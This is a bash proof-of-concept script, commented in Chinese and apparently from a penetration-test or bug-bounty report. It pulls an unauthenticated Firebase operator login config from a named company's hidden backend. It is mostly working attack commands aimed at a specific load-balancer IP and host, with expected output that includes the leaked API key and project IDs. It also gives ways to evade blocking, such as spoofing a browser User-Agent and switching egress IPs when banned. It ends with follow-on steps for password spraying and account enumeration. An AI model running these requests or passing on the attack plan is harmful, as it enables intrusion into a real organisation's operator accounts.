#!/usr/bin/env bash
# ─────────────────────────────────────────────────────────────────────────────
# 隐藏 operator 后端 /session/authconfig?userType=operator 未授权泄露 Firebase 认证配置
# 组件：Fastify 后端（404 为 {"message":"Route GET:/x not found",...} 信封）
# 定性：low / info-leak —— Firebase Web apiKey 属公开型客户端标识；
#       价值在于暴露内部 operator 认证项目与可用登录方式，为针对 operator 身份的
#       后续攻击（Firebase 账号注册/登录、密码喷洒）提供直接入口。
# ─────────────────────────────────────────────────────────────────────────────

# ── 前置条件 ──
# 1) 该 operator 后端域名无公网 DNS 记录，必须把请求定向到承载它的 AWS ALB IP（本例 44.206.54.23），靠 Host 头路由
# 2) ALB 对默认 curl UA 返回 403（server: awselb 固定封禁页）→ 必须带浏览器 User-Agent
# 3) ALB 的 TLS 证书与该 Host 不匹配 → curl 加 -k
# 4) 本机若有 fake-ip DNS 或系统代理，需 --noproxy '*' 直连（可用 DoH 交叉验证真实 IP）

UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/130.0.0.0 Safari/537.36"
ALB="44.206.54.23"
VHOST="api.peakplay.com"

# ── 步骤 0：建 Fastify 404 基线，排除 SPA/通配回退伪造的假阳性 ──
curl -s -k --noproxy '*' -A "$UA" -H "Host: $VHOST" "https://$ALB/xyz"
# 期望：HTTP/2 404
# {"message":"Route GET:/xyz not found","error":"Not Found","statusCode":404}

# ── 步骤 1：核心 PoC —— 零凭据读取 operator 认证配置（无 Authorization / 无 Cookie）──
# 原始请求：
#   GET /session/authconfig?userType=operator HTTP/2
#   Host: api.peakplay.com
#   User-Agent: <浏览器UA>
curl -s -k --noproxy '*' -A "$UA" -H "Host: $VHOST" \
  "https://$ALB/session/authconfig?userType=operator"
# 期望：HTTP/2 200
# {"enabledProviders":["email","google"],
#  "firebaseConfig":{"apiKey":"AIzaSyDMYcp_YXZIGSAeXl-FNrBkeJc0USwfrH8",
#                    "authDomain":"scion-firebase-prod-operators.firebaseapp.com",
#                    "projectId":"scion-firebase-prod-operators",
#                    "storageBucket":"scion-firebase-prod-operators.appspot.com",
#                    "messagingSenderId":"12881396006",
#                    "appId":"1:12881396006:web:7976f6e869fda28d66c1e7"}}

# ── 步骤 2：对照 —— 证明该配置属于 operator 登录面而非 player（排除误报）──
curl -s -k --noproxy '*' -A "$UA" -H "Host: $VHOST" \
  "https://$ALB/session/authconfig?userType=player"
# 期望：200 {"message":"That user type is not supported on this route","code":"UNSUPPORTED_USER_TYPE"}

# ── 判据 ──
# 成立 = 无凭据 GET /session/authconfig?userType=operator 返回 200 且 body 含 firebaseConfig
#        （apiKey/projectId/authDomain/appId 齐全），同时满足：
#        ① 基线 /xyz 是 Fastify 404 信封 → 排除前端通配回退；
#        ② userType=player 被拒 → 配置确属 operator 面。
# 证否 = 该端点返回 401/4xx、body 不含 firebaseConfig、
#        或未授权请求返回与 /xyz 相同的 404 信封 → 判断不成立（或已修复）。

# ── 失败常见原因 ──
# 403 + server: awselb 118B 固定页 → 没带浏览器 UA，或出口 IP 已被 ALB 封禁（换出口 IP 再试）
# 证书报错                         → 没加 -k（ALB 证书与该 vhost 不匹配）
# 打到别的应用 / 503 / 530         → 没带 -H "Host: <后端域名>"（ALB 按 Host 头路由）
# 空回显 / 超时 / 198.18.x.x       → 本机 fake-ip DNS 或系统代理劫持，--noproxy '*' 并用 DoH 验真实 IP
# 401 / 404                        → 端点已修复或路径变体；转从前端 JS bundle 重新收集 /session/* 端点

# ── 拿到配置后的后续利用面 ──
# enabledProviders=["email","google"] + projectId=<operators 项目> → operator Firebase 登录面情报：
# 可对该 authDomain 做注册开放性探测、密码喷洒、账号枚举等 operator 身份攻击的入口侦察；
# appId/messagingSenderId 可用于关联同一 Firebase 项目下的其它客户端（iOS/Android/web）。